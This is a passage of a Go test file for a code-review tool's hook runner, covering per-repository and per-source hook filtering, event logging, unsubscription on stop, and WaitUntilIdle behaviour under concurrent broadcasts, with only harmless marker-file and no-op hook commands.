	hr, broadcaster := setupRunner(t, cfg)

	// Fire event for repoB -- repoA's hooks should NOT fire
	broadcaster.Broadcast(Event{
		Type:  "review.failed",
		TS:    time.Now(),
		JobID: 1,
		Repo:  repoB,
		SHA:   "abc",
		Agent: "test",
		Error: "fail",
	})

	hr.WaitUntilIdle()
	if _, err := os.Stat(markerFile); err == nil {
		require.Condition(t, func() bool {
			return false
		}, "repo hook fired for a different repo's event")
	}
}

func TestHookRunnerStopUnsubscribes(t *testing.T) {
	t.Parallel()
	synctest.Test(t, func(t *testing.T) {
		broadcaster := NewBroadcaster()
		cfg := &config.Config{}

		before := broadcaster.SubscriberCount()
		hr := NewHookRunner(NewStaticConfig(cfg), broadcaster, log.Default())
		afterSub := broadcaster.SubscriberCount()
		assert.Equal(t, before+1, afterSub, "subscriber count after NewHookRunner")

		hr.Stop()
		require.ErrorIs(t, hr.shellCtx.Err(), context.Canceled)
		synctest.Wait()

		afterStop := broadcaster.SubscriberCount()
		assert.Equal(t, before, afterStop, "subscriber count after Stop")
	})
}

// writeRepoConfig writes a .roborev.toml file into repoDir, failing the test on error.
func writeRepoConfig(t *testing.T, repoDir, content string) {
	t.Helper()
	if err := os.WriteFile(filepath.Join(repoDir, ".roborev.toml"), []byte(content), 0o644); err != nil {
		require.Condition(t, func() bool {
			return false
		}, "failed to write .roborev.toml: %v", err)
	}
}

func TestHandleEventLogsWhenHooksFired(t *testing.T) {
	var buf bytes.Buffer
	logger := log.New(&buf, "", 0)

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			{Event: "review.completed", Command: noopCmd()},
			{Event: "review.completed", Command: noopCmd()},
		},
	}

	hr := NewHookRunner(NewStaticConfig(cfg), NewBroadcaster(), logger)
	t.Cleanup(hr.Shutdown)
	hr.handleEvent(Event{
		Type:    "review.completed",
		JobID:   42,
		Repo:    t.TempDir(),
		SHA:     "abc",
		Verdict: "P",
	})

	hr.wg.Wait() // Wait for async goroutines

	logOutput := buf.String()
	if !strings.Contains(logOutput, "fired 2 hook(s)") {
		assert.Condition(t, func() bool {
			return false
		}, "expected log to contain 'fired 2 hook(s)', got %q", logOutput)
	}
	if !strings.Contains(logOutput, "review.completed") {
		assert.Condition(t, func() bool {
			return false
		}, "expected log to contain event type, got %q", logOutput)
	}
	if !strings.Contains(logOutput, "job 42") {
		assert.Condition(t, func() bool {
			return false
		}, "expected log to contain job ID, got %q", logOutput)
	}
}

func TestHandleEventNoLogWhenNoHooksMatch(t *testing.T) {
	var buf bytes.Buffer
	logger := log.New(&buf, "", 0)

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			{Event: "review.completed", Command: "echo test"},
		},
	}

	hr := &HookRunner{cfgGetter: NewStaticConfig(cfg), logger: logger}
	hr.handleEvent(Event{
		Type:  "review.failed",
		JobID: 99,
		Repo:  t.TempDir(),
		SHA:   "abc",
	})

	if strings.Contains(buf.String(), "fired") {
		assert.Condition(t, func() bool {
			return false
		}, "expected no log output when no hooks match, got %q", buf.String())
	}
}

func TestWaitUntilIdle_ConcurrentEvents(t *testing.T) {
	// A dedicated stress test proving WaitUntilIdle waits past the event-processing boundary
	// under timing races and concurrent broadcasts.
	if runtime.GOOS != "windows" {
		t.Parallel()
	}

	iterations := 50
	numEvents := 10
	if runtime.GOOS == "windows" {
		// Each hook starts a PowerShell process on Windows. Keep the test broad
		// enough to exercise concurrent broadcasts without exhausting CI time.
		iterations = 5
		numEvents = 4
	}

	tmpDir := t.TempDir()

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			// We use a command that touches a file to verify execution.
			// It incorporates {job_id} to ensure we can verify each individual event fired.
			{Event: "review.completed", Command: touchCmd(filepath.Join(tmpDir, "job-{job_id}"))},
		},
	}

	for i := range iterations {
		hr, broadcaster := setupRunner(t, cfg)

		var wg sync.WaitGroup

		for j := range numEvents {
			wg.Add(1)
			go func(jobID int64) {
				defer wg.Done()
				broadcaster.Broadcast(Event{
					Type:     "review.completed",
					TS:       time.Now(),
					JobID:    jobID,
					Repo:     tmpDir,
					RepoName: "test",
					SHA:      "abc",
					Agent:    "test",
				})
			}(int64(i*100 + j))
		}

		// Wait for all broadcasts to be enqueued
		wg.Wait()

		// WaitUntilIdle must wait until all hooks for queued events have finished
		hr.WaitUntilIdle()

		// Verify all hook marker files were created
		for j := range numEvents {
			markerFile := filepath.Join(tmpDir, fmt.Sprintf("job-%d", i*100+j))
			if _, err := os.Stat(markerFile); err != nil {
				require.Condition(t, func() bool {
					return false
				}, "iteration %d: marker file for job %d was not created before WaitUntilIdle returned", i, i*100+j)
			}
		}
	}
}

func TestWaitUntilIdle_StopDoesNotDeadlock(t *testing.T) {
	synctest.Test(t, func(t *testing.T) {
		cfg := &config.Config{
			Hooks: []config.HookConfig{
				{Event: "review.completed", Command: "true"},
			},
		}
		b := NewBroadcaster()
		hr := NewHookRunner(NewStaticConfig(cfg), b, log.Default())

		done := make(chan struct{})
		go func() {
			hr.WaitUntilIdle()
			close(done)
		}()

		// Let WaitUntilIdle reach the listener before stopping it.
		synctest.Wait()
		hr.Stop()
		<-done
	})
}

func TestHookEventFires(t *testing.T) {
	assert := assert.New(t)
	assert.True(HookEventFires("review.failed"))
	assert.True(HookEventFires("review.*"))
	assert.False(HookEventFires("review.done"))
	assert.False(HookEventFires("job.*"))
}

func TestHookRunnerSourceFilter(t *testing.T) {
	tmpDir := t.TempDir()
	markerFile := filepath.Join(tmpDir, "source-hook-fired")
	cfg := &config.Config{
		Hooks: []config.HookConfig{{
			Event:   "review.completed",
			Sources: []string{storage.JobSourceCIBranch},
			Command: touchCmd(markerFile),
		}},
	}
	hr, broadcaster := setupRunner(t, cfg)
	event := func(jobID int64, source string) Event {
		return Event{
			Type: "review.completed", TS: time.Now(), JobID: jobID, Repo: tmpDir,
			RepoName: "test", SHA: "abc", Branch: "main", Source: source, Verdict: "F",
		}
	}

	broadcaster.Broadcast(event(1, storage.JobSourceCI))
	broadcaster.Broadcast(event(2, ""))
	hr.WaitUntilIdle()
	assert.NoFileExists(t, markerFile, "pull request and explicit reviews do not match a ci_branch hook")

	broadcaster.Broadcast(event(3, storage.JobSourceCIBranch))
	hr.WaitUntilIdle()
	assert.FileExists(t, markerFile)
}
